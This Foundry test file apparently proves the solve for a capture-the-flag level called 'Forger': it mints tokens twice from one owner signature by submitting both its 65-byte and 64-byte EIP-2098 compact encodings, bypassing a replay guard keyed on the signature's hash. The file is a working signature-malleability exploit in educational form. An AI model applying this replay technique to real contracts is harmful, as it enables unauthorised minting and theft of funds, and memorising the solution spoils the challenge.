// SPDX-License-Identifier: MIT

pragma solidity ^0.8.30;

import { Test } from "forge-std/Test.sol";
import { Forger } from "../src/Forger.sol";
import { ForgerFactory } from "../src/ForgerFactory.sol";
import { SignatureMalleability } from "../exploit/SignatureMalleability.sol";

/// @notice Local proof of the Forger solve. The level marks a signature "used" by
/// `signatureUsed[keccak256(signature)]`, but one owner signature has two encodings
/// `ECDSA.recover` accepts — 65-byte `r‖s‖v` and 64-byte EIP-2098 `r‖vs` — which hash
/// differently. Redeeming both mints 100 + 100 tokens, so `totalSupply() > 100 ether`.
contract ForgerSolverTest is Test {
    using SignatureMalleability for bytes;

    ForgerFactory public factory;
    Forger public forger;

    bytes signature = hex"f73465952465d0595f1042ccf549a9726db4479af99c27fcf826cd59c3ea7809402f4f4be134566025f4db9d4889f73ecb535672730bb98833dafb48cc0825fb1c";
    uint256 amount = 100 ether;
    address receiver = 0x1D96F2f6BeF1202E4Ce1Ff6Dad0c2CB002861d3e;
    bytes32 salt = 0x044852b2a670ade5407e78fb2863c51de9fcb96542a07186fe3aeda6bb8a116d;
    uint256 deadline = 115792089237316195423570985008687907853269984665640564039457584007913129639935;

    function setUp() public {

        address player = vm.addr(1);

        factory = new ForgerFactory();
        forger = Forger(factory.createInstance(player));

    }

    /// Test Plan:
    /// 1. Mint with the original 65-byte signature.
    /// 2. Mint again with its 64-byte EIP-2098 compact form (SignatureMalleability.toCompact):
    ///    same signer, different bytes -> dodges the signatureUsed[keccak256(sig)] guard.
    /// 3. Assert totalSupply exceeds 100 ether.
    function testForgerSolver() public {

        forger.createNewTokensFromOwnerSignature(
            signature,
            receiver,
            amount,
            salt,
            deadline
        );

        forger.createNewTokensFromOwnerSignature(
            signature.toCompact(),
            receiver,
            amount,
            salt,
            deadline
        );

        assertGt(forger.totalSupply(), amount);
    }
}